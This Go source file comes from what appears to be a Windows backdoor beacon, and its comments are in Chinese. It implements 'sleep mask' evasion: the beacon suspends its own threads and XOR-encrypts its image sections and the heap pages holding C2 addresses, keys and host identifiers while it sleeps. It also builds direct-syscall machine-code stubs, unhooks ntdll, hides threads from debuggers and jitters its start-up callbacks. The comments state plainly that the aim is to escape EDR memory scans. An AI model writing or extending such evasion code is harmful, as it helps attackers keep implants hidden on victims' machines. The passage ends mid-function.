//go:build windows && amd64

package main

// 睡眠优化与内存混淆（Sleep Mask）实现。
//
// 背景：360 / EDR 会周期性扫描进程内存（私有可执行页、.rdata 里的 Go 版本串、
// C2 地址、模块路径、pclntab 符号等），一个“睡着的”内存态后门在这类扫描下
// 很容易被识别。Sleep Mask 的思路是：休眠期间把自身映像的节数据加密，醒来前
// 原样解回，扫描器看到的是一段无签名的高熵数据。
//
// 执行模型（关键设计，1.9.1 起）：
//
//	Go 侧：准备排除范围/上下文 → 打开同进程其它线程句柄 → 把映像节改成 RWX →
//	      预挂起除调用方与掩码线程外的全部线程并静置 → 校验线程集合 →
//	      NtResumeThread(掩码线程) → WaitForSingleObject
//	机器码：挂起已挂起线程（二次计数）+ 调用方 → 静置 50ms → 加密各节/堆 →
//	       NtDelayExecution → 解密 → 对全部句柄各恢复一次 → 线程退出
//	Go 侧：醒来后恢复预挂起线程 → 恢复页保护 / 关闭句柄，继续心跳
//
// 为什么挂起/加密/解密都放在机器码里做：
//   - 若在 Go 里先挂起线程再加密，加密期间只要还有 Go 代码执行（反射调机器码、
//     日志、fmt、GC 辅助），就可能撞上被挂起线程持有的运行时锁 → 死锁；或
//     GC/异步抢占把 goroutine 停在半路 → 崩溃。
//   - 机器码线程是裸 Windows 线程，不参与 Go 调度；它挂起所有 Go 线程后独占
//     运行，不碰 Go 堆、不碰 Go 运行时锁，因此没有上述竞态。
//   - Go 侧预挂起其它线程后只做极少量系统调用（静置、重新枚举、恢复掩码线程、
//     进入内核等待），不分配 Go 堆、不写日志；调用方随后由掩码线程挂起，加密
//     窗口内不执行 Go 代码。
//
// 其它要点：
//   - 自身映像定位不依赖 GetModuleHandle(NULL)：反射加载的载荷不是已登记模块，
//     用 VirtualQuery(全局变量地址) 取分配基址，再校验 MZ/PE 头；
//   - 页保护必须用 PAGE_EXECUTE_READWRITE：加密期间 .text 也要保持可执行；
//   - 任何一步失败都回退为普通 NtDelayExecution 睡眠，不中断心跳。

import (
	"bytes"
	"context"
	"encoding/binary"
	"errors"
	"fmt"
	"log"
	"os"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
	"unsafe"
)

// sleepMaskDisabled 为 true 时关闭睡眠混淆（测试与排障用）。
var sleepMaskDisabled bool

// maskSelfTestMarker 是自检标记：它位于自身映像的只读数据节，睡眠期间应当
// 在进程内存里读不到（外部扫描工具用它验证 Sleep Mask 是否生效）。
const maskSelfTestMarker = "XT_MASK_SELFTEST_MARKER_0f3c9d7a"

// maskImageOnlyMarkerText 是 maskImageOnlyMarker 的文本形态（外部扫描器的标记）。
const maskImageOnlyMarkerText = "XT_IMAGE_ONLY_MARKER_7b2e84c1d5a90f632e41"

// maskImageOnlyMarker 是只存在于映像里、从不打印/不拷贝到堆的标记：编译器把它
// 放在 .data 节，外部扫描工具用它可以精确判断「映像节是否已被加密」——打印过的
// 标记会在堆上留下副本，干扰判断。
var maskImageOnlyMarker = [48]byte{
	'X', 'T', '_', 'I', 'M', 'A', 'G', 'E', '_', 'O', 'N', 'L', 'Y', '_',
	'M', 'A', 'R', 'K', 'E', 'R', '_', '7', 'b', '2', 'e', '8', '4', 'c',
	'1', 'd', '5', 'a', '9', '0', 'f', '6', '3', '2', 'e', '4', '1',
}

// threadEntry32 是 THREADENTRY32（x64）。
type threadEntry32 struct {
	Size           uint32
	Usage          uint32
	ThreadID       uint32
	OwnerProcessID uint32
	BasePri        int32
	DeltaPri       int32
	Flags          uint32
}

// memoryBasicInformation 是 MEMORY_BASIC_INFORMATION（x64）。
type memoryBasicInformation struct {
	BaseAddress       uintptr
	AllocationBase    uintptr
	AllocationProtect uint32
	_                 uint32
	RegionSize        uintptr
	State             uint32
	Protect           uint32
	Type              uint32
	_                 uint32
}

// maskRegion 是一段需要加密的映像范围。
type maskRegion struct {
	addr uintptr
	size uintptr
}

const (
	th32csSnapThread = 0x00000004
	smPageExecRW     = 0x40
	smMemCommit      = 0x1000
	smMemPrivate     = 0x20000
	maskPageSize     = 0x1000
	// sleepMaskMinDuration 以下的睡眠不做混淆：收益小、失败面大。
	sleepMaskMinDuration = 500 * time.Millisecond
	// sleepMaskMaxThreads 是每轮挂起的线程数上限（正常进程远小于此值）。
	sleepMaskMaxThreads = 1024
	// maxImageSections 是自身映像参与加密的节数上限（正常 PE 远小于此值）。
	maxImageSections = 96
	// maxMaskRegions 是单轮参与加密的「范围」上限（映像节 + 堆页）。
	maxMaskRegions = 1024
	// maskCtxSize 是机器码上下文的固定头长度（后面紧跟两个指针指向的数组）。
	// +0x40 是「挂起后、加密前的静置等待」参数（100ns 单位，负数）。
	maskCtxSize = 0x48

	// ctx arena：机器码上下文与句柄/范围数组放在一块独立的 VirtualAlloc 页里。
	//
	// 不能放 Go 堆：堆加密模式下这块内存自己也会被加密，机器码就读不到上下文了。
	maskArenaSize  = 0x8000
	maskHandlesOff = 0x0100
	maskEntriesOff = 0x3000
	maskMaxEntries = 1024
	maskMaxHandles = 1024

	// 堆加密的总量护栏：超过阈值的进程退回「只加密敏感字符串所在页」。
	maskHeapFullMaxTotal = 64 << 20
	maskHeapRegionMax    = 32 << 20
	maskNeedleMaxScan    = 256 << 20
	maskNeedleMaxPages   = 1024
)

var (
	smKernel32 = syscall.NewLazyDLL("kernel32.dll")

	smCreateSnap      = smKernel32.NewProc("CreateToolhelp32Snapshot")
	smThreadFirst     = smKernel32.NewProc("Thread32First")
	smThreadNext      = smKernel32.NewProc("Thread32Next")
	smGetCurTID       = smKernel32.NewProc("GetCurrentThreadId")
	smGetCurPID       = smKernel32.NewProc("GetCurrentProcessId")
	smVirtualAlloc    = ntProcVirtualAlloc
	smVirtualFree     = smKernel32.NewProc("VirtualFree")
	smVirtualProt     = ntProcVirtualProtect
	smSetCtrlHdl      = smKernel32.NewProc("SetConsoleCtrlHandler")
	smCreateThread    = smKernel32.NewProc("CreateThread")
	smWaitSingle      = smKernel32.NewProc("WaitForSingleObject")
	smTerminateThread = smKernel32.NewProc("TerminateThread")

	// 机器码跳板（惰性构建，进程内只构建一次）。
	maskStubOnce sync.Once
	maskStubAddr uintptr
	maskStubErr  error

	// 自身映像节范围（惰性解析）。
	maskRegionsOnce sync.Once
	maskRegions     []maskRegion
	maskRegionsErr  error

	// maskMutex 串行化睡眠混淆：同一时刻只允许一个线程改自身映像。
	maskMutex sync.Mutex

	// ctx arena：机器码上下文 + 句柄数组 + 范围数组（独立 VirtualAlloc 页）。
	maskArenaOnce sync.Once
	maskArenaPtr  unsafe.Pointer
	maskArenaErr  error

	// 堆加密策略（newBeacon 时按配置/环境变量设置）。
	maskHeapModeOption string
	maskNeedles        [][]byte

	// 敏感字符串页扫描缓存：字符串地址稳定，短时间不必每轮重扫。
	maskNeedleMu    sync.Mutex
	maskNeedleCache []maskRegion
	maskNeedleAt    time.Time
	maskNeedleScan  uintptr

	// maskPlanInfo 是最近一轮的规划描述（自检/日志用）。
	maskPlanInfo string
)

// maskDebug 把诊断标记写到 XT_MASK_DEBUG_FILE 指定文件（排障用；未设置时无操作）。
func maskDebugEnabled() bool { return os.Getenv("XT_MASK_DEBUG_FILE") != "" }

func maskDebug(format string, a ...interface{}) {
	path := os.Getenv("XT_MASK_DEBUG_FILE")
	if path == "" {
		return
	}
	f, err := os.OpenFile(path, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o600)
	if err != nil {
		return
	}
	defer f.Close()
	args := make([]interface{}, 0, len(a)+1)
	args = append(args, time.Now().Format("15:04:05.000"))
	args = append(args, a...)
	fmt.Fprintf(f, "%s "+format+"\n", args...)
}

// threadBasicInformation 是 THREAD_BASIC_INFORMATION（x64）。
type threadBasicInformation struct {
	ExitStatus     int32
	_              uint32
	TebBaseAddress uintptr
	UniqueProcess  uintptr
	UniqueThread   uintptr
	AffinityMask   uintptr
	Priority       int32
	BasePriority   int32
}

// maskSelfTestPhaseFile 是自检阶段文件：外部内存扫描工具据此区分「清醒」与
// 「混淆睡眠」阶段，验证睡眠期间进程内存里读不到映像标记。
func maskSelfTestPhaseFile() string {
	if p := os.Getenv("XT_MASK_PHASE_FILE"); p != "" {
		return p
	}
	return ""
}

func writeMaskPhase(phase string) {
	path := maskSelfTestPhaseFile()
	if path == "" {
		return
	}
	_ = os.WriteFile(path, []byte(phase), 0o600)
}

// runSleepMaskSelfTest 是 `beacon-tcp -mask-test` 的自检入口：不连监听器，只
// 反复“打印标记 → 混淆睡眠 → 校验映像完好”，用来在被测机上验证 Sleep Mask。
func runSleepMaskSelfTest() {
	if runtime.GOOS != "windows" {
		fmt.Println("mask-test: 仅 Windows x64 支持")
		return
	}
	stealthStart()
	// 自检模式：把两个测试标记也加入敏感字符串 needles，用来验证堆上的副本
	// 在睡眠期间同样不可见。
	maskNeedles = append(maskNeedles,
		[]byte(maskSelfTestMarker),
		[]byte(maskImageOnlyMarkerText),
	)
	pid := os.Getpid()
	fmt.Printf("mask-test: pid=%d marker=%s\n", pid, maskSelfTestMarker)
	fmt.Printf("mask-test: image-only-marker=%s addr=0x%X\n",
		string(maskImageOnlyMarker[:]), uintptr(unsafe.Pointer(&maskImageOnlyMarker[0])))
	base, size, ok := selfImageBase()
	if ok {
		fmt.Printf("mask-test: image base=0x%X size=0x%X\n", base, size)
	}
	regions, err := ownImageRegions()
	fmt.Printf("mask-test: regions=%d err=%v\n", len(regions), err)
	for i, r := range regions {
		fmt.Printf("mask-test: region[%d] addr=0x%X size=0x%X\n", i, r.addr, r.size)
	}
	testSecs := 3
	if v := strings.TrimSpace(os.Getenv("XT_MASK_TEST_SECONDS")); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 && n <= 120 {
			testSecs = n
		}
	}
	for i := 0; i < 30; i++ {
		writeMaskPhase("AWAKE")
		fmt.Printf("mask-test: AWAKE cycle=%d marker=%s\n", i, maskSelfTestMarker)
		time.Sleep(1500 * time.Millisecond)
		start := time.Now()
		writeMaskPhase("SLEEPING")
		err := sleepMasked(time.Duration(testSecs) * time.Second)
		writeMaskPhase("AWAKE")
		fmt.Printf("mask-test: DONE cycle=%d elapsed=%s err=%v plan=[%s] marker=%s\n",
			i, time.Since(start), err, maskPlanInfo, maskSelfTestMarker)
	}
}

// disableSleepMaskForTests 供测试在 TestMain 里关闭混淆。
func disableSleepMaskForTests() { sleepMaskDisabled = true }

// setSleepMaskPolicy 按配置/环境变量设置堆加密模式与敏感字符串 needles。
//
// needles 用来在「不能全堆加密」的宿主进程里定位敏感字符串副本所在的页：
// PSK、C2 地址、主机名、用户名、链路密钥等长期 IOC。
func setSleepMaskPolicy(cfg *config, hostname, username, localIP string) {
	mode := strings.TrimSpace(cfg.SleepMaskHeap)
	if env := strings.TrimSpace(os.Getenv("XT_SLEEP_MASK_HEAP")); env != "" {
		mode = env
	}
	maskHeapModeOption = strings.ToLower(mode)
	needles := make([][]byte, 0, 8)
	add := func(s string) {
		s = strings.TrimSpace(s)
		if len(s) < 8 {
			return
		}
		for _, exist := range needles {
			if string(exist) == s {
				return
			}
		}
		needles = append(needles, []byte(s))
	}
	add(cfg.PSK)
	add(cfg.ListenerAddr)
	add(hostname)
	add(username)
	add(localIP)
	add(cfg.Lateral.LinkKey)
	maskNeedles = needles
}

// sleepMaskVerbose 判断是否需要打印混淆过程日志。
func sleepMaskVerbose() bool { return os.Getenv("XT_SLEEP_MASK_VERBOSE") == "1" }

// sleepMaskUsable 判断当前环境能否执行睡眠混淆。
func sleepMaskUsable() bool {
	if sleepMaskDisabled || runtime.GOARCH != "amd64" {
		return false
	}
	if os.Getenv("XT_NO_SLEEP_MASK") == "1" {
		return false
	}
	if !ntAvailable() {
		return false
	}
	regions, err := ownImageRegions()
	if err != nil || len(regions) == 0 {
		return false
	}
	if _, err := maskStub(); err != nil {
		return false
	}
	return true
}

// stealthStart 在进程启动早期调用：恢复 ntdll、隐藏调试器附加、安静化控制台。
func stealthStart() {
	// 忽略控制台 Ctrl+C：睡眠混淆期间若由新线程跑 Go 的信号处理代码，会用到
	// 被加密的代码页。后门不需要控制台中断语义（下线走 0x001 任务）。
	smSetCtrlHdl.Call(0, 1)
	ntInit()
	patched, err := ntUnhookReport()
	hideCurrentThreadFromDebugger()
	if err != nil {
		log.Printf("[stealth] Nt 层不可用（降级为普通 API）：%v", err)
		return
	}
	log.Printf("[stealth] ntdll 已从磁盘干净副本恢复（%d 字节差异），syscall gadget=0x%X", patched, ntL.gadget)
	if debuggerAttached() {
		log.Printf("[stealth] 检测到调试器附加（仅记录，不退出）")
	}
}

// startupDelay 在首次回连前随机等待，打散“进程启动后立刻外联”的行为特征。
func startupDelay(configuredSeconds int) {
	secs := configuredSeconds
	if secs <= 0 {
		secs = 2
	}
	if secs > 60 {
		secs = 60
	}
	base := time.Duration(secs) * time.Second
	// 在 [0.75x, 1.25x] 之间抖动。
	jitter := time.Duration(time.Now().UnixNano()%int64(base/2)) - base/4
	d := base + jitter
	if d <= 0 {
		d = base
	}
	if sleepMaskVerbose() {
		log.Printf("[stealth] 启动延迟 %s", d)
	}
	time.Sleep(d)
}

// sleepContext 是可取消的睡眠入口：优先睡眠混淆，其次 NtDelayExecution，最后
// 回退 Go 计时器。ctx 取消语义在睡眠结束后检查（睡眠期间不打断，避免半加密）。
func sleepContext(ctx context.Context, d time.Duration, disableMask bool) error {
	if d <= 0 {
		return nil
	}
	if ctx.Err() != nil {
		return ctx.Err()
	}
	// 任务执行期间不做混淆：挂起线程会拖慢任务，且任务里新起的 Go 线程可能在
	// 映像加密窗口内执行代码（实测注入链路 + 混淆并发会带走宿主进程）。
	if taskInFlight() {
		ntDelayExecution(d)
		return ctx.Err()
	}
	if !disableMask && d >= sleepMaskMinDuration && sleepMaskUsable() {
		if err := sleepMasked(d); err == nil {
			return ctx.Err()
		} else if sleepMaskVerbose() {
			log.Printf("[stealth] 睡眠混淆失败，回退普通睡眠：%v", err)
		}
	}
	ntDelayExecution(d)
	return ctx.Err()
}

// ntSleep 是无 ctx 的睡眠（启动延迟等场景）。
func ntSleep(d time.Duration) {
	if d <= 0 {
		return
	}
	if ntAvailable() {
		ntDelayExecution(d)
		return
	}
	time.Sleep(d)
}

// selfImageAnchor 是定位自身映像用的锚点：它落在主映像的节里，用 VirtualQuery
// 反查分配基址即可拿到映像基址（对反射加载的载荷同样成立）。
var selfImageAnchor byte

// selfImageBase 返回当前进程主映像的基址与 SizeOfImage。
func selfImageBase() (base uintptr, size uint32, ok bool) {
	fn := uintptr(unsafe.Pointer(&selfImageAnchor))
	var mbi memoryBasicInformation
	r, _, _ := ntProcVirtualQuery.Call(fn, uintptr(unsafe.Pointer(&mbi)), unsafe.Sizeof(mbi))
	if r == 0 {
		return 0, 0, false
	}
	base = mbi.AllocationBase
	if base == 0 {
		return 0, 0, false
	}
	// 校验 MZ + PE 签名 + PE32+。
	mz := (*[2]byte)(unsafe.Pointer(base))
	if mz[0] != 'M' || mz[1] != 'Z' {
		return 0, 0, false
	}
	lfanew := *(*int32)(unsafe.Add(unsafe.Pointer(base), 0x3C))
	if lfanew <= 0 || lfanew > 0x1000 {
		return 0, 0, false
	}
	sig := (*[4]byte)(unsafe.Add(unsafe.Pointer(base), uintptr(lfanew)))
	if sig[0] != 'P' || sig[1] != 'E' || sig[2] != 0 || sig[3] != 0 {
		return 0, 0, false
	}
	opt := uintptr(lfanew) + 24
	if *(*uint16)(unsafe.Add(unsafe.Pointer(base), opt)) != 0x20b {
		return 0, 0, false
	}
	size = *(*uint32)(unsafe.Add(unsafe.Pointer(base), opt+0x38))
	if size == 0 || size > 512<<20 {
		return 0, 0, false
	}
	return base, size, true
}

// ownImageRegions 解析自身映像的节表，返回需要加密的节范围（不含 PE 头）。
//
//go:nocheckptr
func ownImageRegions() ([]maskRegion, error) {
	maskRegionsOnce.Do(func() {
		base, size, ok := selfImageBase()
		if !ok {
			maskRegionsErr = errors.New("取不到自身映像基址")
			return
		}
		hdr := unsafe.Pointer(base)
		lfanew := *(*int32)(unsafe.Add(hdr, 0x3C))
		fileHdr := uintptr(lfanew) + 4
		numSections := int(*(*uint16)(unsafe.Add(hdr, fileHdr+2)))
		optSize := int(*(*uint16)(unsafe.Add(hdr, fileHdr+16)))
		opt := uintptr(lfanew) + 24
		secTab := opt + uintptr(optSize)
		if numSections <= 0 || numSections > 96 {
			maskRegionsErr = fmt.Errorf("节数量异常：%d", numSections)
			return
		}
		regions := make([]maskRegion, 0, numSections)
		for i := 0; i < numSections; i++ {
			off := secTab + uintptr(i)*40
			va := *(*uint32)(unsafe.Add(hdr, off+12))
			vsize := *(*uint32)(unsafe.Add(hdr, off+8))
			rawSize := *(*uint32)(unsafe.Add(hdr, off+16))
			if vsize == 0 || va == 0 || va >= size {
				continue
			}
			// 只加密“有文件内容”的部分（RawSize）：VirtualSize 的尾部是零填充的
			// bss/未初始化区，没有静态特征，加密它只会白白烧 CPU（Go 的 .data
			// 常见 30MB+ 的零尾）。纯 bss 节 RawSize=0，整节跳过。
			if rawSize == 0 {
				continue
			}
			encSize := vsize
			if encSize > rawSize {
				encSize = rawSize
			}
			if va+encSize > size {
				encSize = size - va
			}
			if encSize == 0 {
				continue
			}
			regions = append(regions, maskRegion{addr: base + uintptr(va), size: uintptr(encSize)})
			if len(regions) >= maxImageSections {
				break
			}
		}
		if len(regions) == 0 {
			maskRegionsErr = errors.New("自身映像没有可加密的节")
			return
		}
		maskRegions = regions
	})
	return maskRegions, maskRegionsErr
}

// maskStub 返回自包含的「挂起线程 + 加解密 + 休眠 + 恢复线程」机器码地址。
func maskStub() (uintptr, error) {
	maskStubOnce.Do(func() {
		ntInit()
		ssnDelay, ok1 := ntSSN("NtDelayExecution")
		ssnSuspend, ok2 := ntSSN("NtSuspendThread")
		ssnResume, ok3 := ntSSN("NtResumeThread")
		if !ok1 || !ok2 || !ok3 {
			maskStubErr = errors.New("解析 Nt* 系统调用号失败")
			return
		}
		var gadget uintptr
		if ntL.ready {
			gadget = ntL.gadget
		}
		code, err := buildMaskStub(ssnDelay, ssnSuspend, ssnResume, gadget)
		if err != nil {
			maskStubErr = err
			return
		}
		mem, _, _ := smVirtualAlloc.Call(0, 0x1000, ntMemCommit|ntMemReserve, pageRW)
		if mem == 0 {
			maskStubErr = errors.New("掩码机器码分配失败")
			return
		}
		dst := unsafe.Slice((*byte)(unsafe.Pointer(mem)), len(code))
		copy(dst, code)
		var old uint32
		smVirtualProt.Call(mem, 0x1000, ntPageExecuteRead, uintptr(unsafe.Pointer(&old)))
		maskStubAddr = mem
	})
	return maskStubAddr, maskStubErr
}

// buildMaskStub 生成 Sleep Mask 机器码。
//
// 上下文（rcx 指向本进程堆上的 maskCtxScratch）布局：
//
//	+0x00 count       (u64) 节数量
//	+0x08 delay       (i64) NtDelayExecution 相对时长（100ns，负数）
//	+0x10 seed        (u64) 密钥种子
//	+0x18 ssnDelay    (u32)
//	+0x1C ssnSuspend  (u32)
//	+0x20 ssnResume   (u32)
//	+0x24 pad         (u32)
//	+0x28 handleCount (u64)
//	+0x30 handlesPtr  (u64) → uint64[handleCount]，每个是线程句柄
//	+0x38 entriesPtr  (u64) → {addr u64, size u64}[count]
//
// 机器码流程：保存非易失寄存器 → 对 handles 逐个挂起（调用方通常已预挂起其余
// 线程，此处是二次计数）并挂起调用方 → 静置 50ms → 加密各节/堆 → 睡眠 →
// 解密各节/堆 → 对 handles 逐个恢复一次 → 恢复寄存器 → ret（线程退出）。
func buildMaskStub(ssnDelay, ssnSuspend, ssnResume uint32, gadget uintptr) ([]byte, error) {
	useGadget := gadget != 0
	a := &x64Asm{labels: map[string]int{}}

	// 保存非易失寄存器（Windows x64：rbx,rbp,rsi,rdi,r12-r15）。
	a.bytes(0x53, 0x55, 0x56, 0x57)                         // push rbx/rbp/rsi/rdi
	a.bytes(0x41, 0x54, 0x41, 0x55, 0x41, 0x56, 0x41, 0x57) // push r12-r15
	a.bytes(0x48, 0x89, 0xCB)                               // mov rbx, rcx
	a.movRegImm64(0xBC, uint64(6364136223846793005))        // mov r12, LCG mult
	a.movRegImm64(0xBD, uint64(1442695040888963407))        // mov r13, LCG inc
	a.bytes(0x4C, 0x8B, 0x73, 0x10)                         // mov r14, [rbx+0x10] (seed)
	if useGadget {
		a.bytes(0x48, 0xBD) // mov rbp, gadget
		a.imm64(uint64(gadget))
	}

	// ---- 挂起其余线程 ----
	a.bytes(0x45, 0x31, 0xFF) // xor r15d, r15d
	a.label("sloop")
	a.bytes(0x4C, 0x3B, 0x7B, 0x28) // cmp r15, [rbx+0x28] (handleCount)
	a.jcc(0x83, "sdone")            // jae sdone
	a.bytes(0x4C, 0x8B, 0x4B, 0x30) // mov r9, [rbx+0x30] (handlesPtr)
	a.bytes(0x4C, 0x89, 0xF8)       // mov rax, r15
	a.bytes(0x48, 0xC1, 0xE0, 0x03) // shl rax, 3
	a.bytes(0x49, 0x01, 0xC1)       // add r9, rax
	a.bytes(0x49, 0x8B, 0x09)       // mov rcx, [r9]
	a.bytes(0x31, 0xD2)             // xor edx, edx
	a.bytes(0x49, 0x89, 0xCA)       // mov r10, rcx
	a.bytes(0x8B, 0x43, 0x1C)       // mov eax, [rbx+0x1C] (ssnSuspend)
	a.syscallEmit(useGadget)
	a.bytes(0x49, 0xFF, 0xC7) // inc r15
	a.jmp("sloop")
	a.label("sdone")

	// ---- 挂起后静置：NtSuspendThread 返回不代表目标线程已停在用户态外；
	//      给内核完成挂起/APC 一点时间，避免加密刚开始时还有线程在密文页上执行。
	a.bytes(0x31, 0xC9)             // xor ecx, ecx
	a.bytes(0x48, 0x8D, 0x53, 0x40) // lea rdx, [rbx+0x40] (settleDelay)
	a.bytes(0x49, 0x89, 0xCA)       // mov r10, rcx
	a.bytes(0x8B, 0x43, 0x18)       // mov eax, [rbx+0x18] (ssnDelay)
	a.syscallEmit(useGadget)

	// ---- 加密 ----
	a.call("crypt")

	// ---- NtDelayExecution(FALSE, &ctx->delay) ----
	a.bytes(0x31, 0xC9)             // xor ecx, ecx
	a.bytes(0x48, 0x8D, 0x53, 0x08) // lea rdx, [rbx+8]
	a.bytes(0x49, 0x89, 0xCA)       // mov r10, rcx
	a.bytes(0x8B, 0x43, 0x18)       // mov eax, [rbx+0x18] (ssnDelay)
	a.syscallEmit(useGadget)

	// ---- 解密 ----
	a.call("crypt")

	// ---- 恢复其余线程 ----
	a.bytes(0x45, 0x31, 0xFF) // xor r15d, r15d
	a.label("rloop")
	a.bytes(0x4C, 0x3B, 0x7B, 0x28) // cmp r15, [rbx+0x28]
	a.jcc(0x83, "rdone")
	a.bytes(0x4C, 0x8B, 0x4B, 0x30) // mov r9, [rbx+0x30]
	a.bytes(0x4C, 0x89, 0xF8)       // mov rax, r15
	a.bytes(0x48, 0xC1, 0xE0, 0x03) // shl rax, 3
	a.bytes(0x49, 0x01, 0xC1)       // add r9, rax
	a.bytes(0x49, 0x8B, 0x09)       // mov rcx, [r9]
	a.bytes(0x31, 0xD2)             // xor edx, edx
	a.bytes(0x49, 0x89, 0xCA)       // mov r10, rcx
	a.bytes(0x8B, 0x43, 0x20)       // mov eax, [rbx+0x20] (ssnResume)
	a.syscallEmit(useGadget)
	a.bytes(0x49, 0xFF, 0xC7) // inc r15
	a.jmp("rloop")
	a.label("rdone")

	// ---- 恢复寄存器并返回 ----
	a.bytes(0x41, 0x5F, 0x41, 0x5E, 0x41, 0x5D, 0x41, 0x5C) // pop r15,r14,r13,r12
	a.bytes(0x5F, 0x5E, 0x5D, 0x5B)                         // pop rdi,rsi,rbp,rbx
	a.bytes(0xC3)                                           // ret

	// ---- 加密/解密子程序（同一段代码，对称可逆） ----
	a.label("crypt")
	a.bytes(0x55, 0x56, 0x57) // push rbp/rsi/rdi
	a.bytes(0x4C, 0x89, 0xF5) // mov rbp, r14 (key = seed)
	a.bytes(0x31, 0xF6)       // xor esi, esi
	a.label("outer")
	a.bytes(0x48, 0x3B, 0x33)       // cmp rsi, [rbx] (count)
	a.jcc(0x83, "done")             // jae done
	a.bytes(0x4C, 0x8B, 0x4B, 0x38) // mov r9, [rbx+0x38] (entriesPtr)
	a.bytes(0x48, 0x89, 0xF0)       // mov rax, rsi
	a.bytes(0x48, 0xC1, 0xE0, 0x04) // shl rax, 4
	a.bytes(0x49, 0x01, 0xC1)       // add r9, rax
	a.bytes(0x49, 0x8B, 0x39)       // mov rdi, [r9] (addr)
	a.bytes(0x49, 0x8B, 0x49, 0x08) // mov rcx, [r9+8] (size)
	// key = key ^ (i * 0x9E3779B97F4A7C15)
	a.bytes(0x48, 0x89, 0xF0) // mov rax, rsi
	a.bytes(0x49, 0xBB)       // mov r11, const
	a.imm64(0x9E3779B97F4A7C15)
	a.bytes(0x49, 0x0F, 0xAF, 0xC3) // imul rax, r11
	a.bytes(0x48, 0x31, 0xC5)       // xor rbp, rax
	a.label("inner")
	a.bytes(0x48, 0x85, 0xC9)       // test rcx, rcx
	a.jcc(0x84, "next")             // jz next
	a.bytes(0x49, 0x0F, 0xAF, 0xEC) // imul rbp, r12
	a.bytes(0x4C, 0x01, 0xED)       // add rbp, r13
	a.bytes(0x89, 0xE8)             // mov eax, ebp
	a.bytes(0x30, 0x07)             // xor byte ptr [rdi], al
	a.bytes(0x48, 0xFF, 0xC7)       // inc rdi
	a.bytes(0x48, 0xFF, 0xC9)       // dec rcx
	a.jmp("inner")
	a.label("next")
	a.bytes(0x48, 0xFF, 0xC6) // inc rsi
	a.jmp("outer")
	a.label("done")
	a.bytes(0x5F, 0x5E, 0x5D) // pop rdi/rsi/rbp
	a.bytes(0xC3)             // ret
	return a.resolve()
}

// syscallEmit 生成一次系统调用：gadget 可用时跳进 ntdll 的 syscall;ret，
// 否则直接在本线程执行 syscall 指令。调用前要求 rax=SSN、r10=第一个参数。
func (a *x64Asm) syscallEmit(useGadget bool) {
	if useGadget {
		a.bytes(0xFF, 0xD5) // call rbp（rbp 在入口保存为 ntdll 的 syscall;ret 地址）
		return
	}
	a.bytes(0x0F, 0x05) // syscall
}

// x64Asm 是够用的最小 x64 机器码拼装器（只做 rel32 修补）。
type x64Asm struct {
	code   []byte
	labels map[string]int
	fixups []asmFixup
}

type asmFixup struct {
	pos   int
	label string
}

func (a *x64Asm) bytes(b ...byte) { a.code = append(a.code, b...) }

func (a *x64Asm) imm32(v uint32) {
	var tmp [4]byte
	binary.LittleEndian.PutUint32(tmp[:], v)
	a.code = append(a.code, tmp[:]...)
}

func (a *x64Asm) imm64(v uint64) {
	var tmp [8]byte
	binary.LittleEndian.PutUint64(tmp[:], v)
	a.code = append(a.code, tmp[:]...)
}

// movRegImm64 生成 49 BC..BF + imm64（mov r12..r15, imm64）。
func (a *x64Asm) movRegImm64(opcode byte, v uint64) {
	a.bytes(0x49, opcode)
	a.imm64(v)
}

func (a *x64Asm) label(name string) { a.labels[name] = len(a.code) }

// call 生成 E8 rel32。
func (a *x64Asm) call(label string) {
	a.bytes(0xE8)
	a.fixups = append(a.fixups, asmFixup{pos: len(a.code), label: label})
	a.imm32(0)
}

// jmp 生成 E9 rel32。
func (a *x64Asm) jmp(label string) {
	a.bytes(0xE9)
	a.fixups = append(a.fixups, asmFixup{pos: len(a.code), label: label})
	a.imm32(0)
}

// jcc 生成 0F 8x rel32。
func (a *x64Asm) jcc(cond byte, label string) {
	a.bytes(0x0F, cond)
	a.fixups = append(a.fixups, asmFixup{pos: len(a.code), label: label})
	a.imm32(0)
}

func (a *x64Asm) resolve() ([]byte, error) {
	for _, f := range a.fixups {
		target, ok := a.labels[f.label]
		if !ok {
			return nil, fmt.Errorf("未定义的标签：%s", f.label)
		}
		rel := int32(target - (f.pos + 4))
		binary.LittleEndian.PutUint32(a.code[f.pos:f.pos+4], uint32(rel))
	}
	return a.code, nil
}

// runStubOnThread 用 CreateThread 在独立原生线程里执行机器码，并等待其结束。
//
// 只用于单元测试（自定义机器码上下文）；生产路径见 sleepMasked：它先以挂起状态
// 创建掩码线程（以便把线程栈/TEB 排除在堆加密之外），填好上下文后再恢复运行。
func runStubOnThread(stub, ctx uintptr, timeout time.Duration) error {
	var tid uint32
	th, _, lastErr := smCreateThread.Call(0, 0, stub, ctx, 0, uintptr(unsafe.Pointer(&tid)))
	if th == 0 {
		return fmt.Errorf("创建掩码线程失败：%v", lastErr)
	}
	defer syscall.CloseHandle(syscall.Handle(th))
	r, _, _ := smWaitSingle.Call(th, uintptr(timeout.Milliseconds()))
	switch r {
	case 0: // WAIT_OBJECT_0
		return nil
	case 0x102: // WAIT_TIMEOUT
		return errors.New("掩码线程超时")
	default:
		return fmt.Errorf("等待掩码线程失败：%d", r)
	}
}

// ---- 堆加密（敏感字符串副本 / 私有堆）支持 ----

const createSuspended = 0x00000004

func alignDown(v, a uintptr) uintptr { return v &^ (a - 1) }
func alignUp(v, a uintptr) uintptr   { return (v + a - 1) &^ (a - 1) }

// maskArena 返回机器码上下文与句柄/范围数组所在的独立 VirtualAlloc 页。
//
// 必须是独立分配：堆加密模式下 Go 堆会被加密，上下文放堆里机器码就读不到了。
func maskArena() (unsafe.Pointer, error) {
	maskArenaOnce.Do(func() {
		mem, _, _ := smVirtualAlloc.Call(0, maskArenaSize, smMemCommit|ntMemReserve, pageRW)
		if mem == 0 {
			maskArenaErr = errors.New("分配掩码上下文页失败")
			return
		}
		maskArenaPtr = unsafe.Pointer(mem)
	})
	return maskArenaPtr, maskArenaErr
}

// processPeb 返回当前进程 PEB 地址（堆加密需要排除 PEB 页）。
func processPeb() uintptr {
	// PROCESS_BASIC_INFORMATION（x64）：ExitStatus(4)+pad(4) / PebBaseAddress ...
	var buf [48]byte
	var ret uint32
	st, err := ntCall("NtQueryInformationProcess", ntCurrentProcessPseudo, 0,
		uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)), uintptr(unsafe.Pointer(&ret)))
